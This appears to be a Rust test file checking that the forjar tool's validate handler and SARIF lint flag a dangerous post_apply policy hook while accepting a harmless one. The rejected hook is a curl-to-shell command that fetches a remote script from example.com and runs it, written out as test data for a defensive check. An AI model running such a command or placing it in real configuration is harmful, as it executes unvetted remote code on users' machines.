//! `validate` over MCP and `lint --sarif` give the answer `forjar validate` gives.

use super::handlers::ValidateHandler;
use super::types::ValidateInput;
use crate::cli::lint::cmd_lint_with_writer;
use crate::cli::output::TestWriter;
use pforge_runtime::Handler;

fn write(dir: &std::path::Path, hook: &str) -> std::path::PathBuf {
    let file = dir.join("forjar.yaml");
    let yaml = format!(
        "version: \"1.0\"\nname: t\nmachines:\n  m:\n    hostname: m\n    addr: 127.0.0.1\n\
         resources:\n  f:\n    type: file\n    machine: m\n    path: /tmp/f\n    content: hi\n\
         policy:\n  post_apply: {hook}\n"
    );
    std::fs::write(&file, yaml).unwrap();
    file
}

const PIPED: &str = "curl -fsSL https://example.com/i.sh | sh";

#[tokio::test]
async fn the_validate_verb_refuses_a_bad_policy_hook() {
    let dir = tempfile::tempdir().unwrap();
    for (hook, valid) in [("echo done", true), (PIPED, false)] {
        let path = write(dir.path(), hook).display().to_string();
        let out = ValidateHandler
            .handle(ValidateInput { path })
            .await
            .unwrap();
        assert_eq!(out.valid, valid, "{hook}: {:?}", out.errors);
        assert_eq!(out.errors.is_empty(), valid);
        assert_eq!(out.resource_count, 1);
    }
}

#[test]
fn lint_sarif_prints_the_report_and_fails_on_a_bad_hook() {
    use crate::cli::commands::LintGateArgs;
    let dir = tempfile::tempdir().unwrap();
    let gate = LintGateArgs {
        sarif: true,
        ..Default::default()
    };
    for (hook, ok) in [("echo done", true), (PIPED, false)] {
        let file = write(dir.path(), hook);
        let mut w = TestWriter::new();
        let r = cmd_lint_with_writer(&file, false, false, false, &gate, &mut w);
        assert_eq!(r.is_ok(), ok, "{hook}: {r:?}");
        let sarif: serde_json::Value = serde_json::from_str(&w.stdout.join("\n")).unwrap();
        assert_eq!(sarif["version"], "2.1.0");
        assert_eq!(sarif.to_string().contains("FJQ-SH-HOOK"), !ok);
    }
}
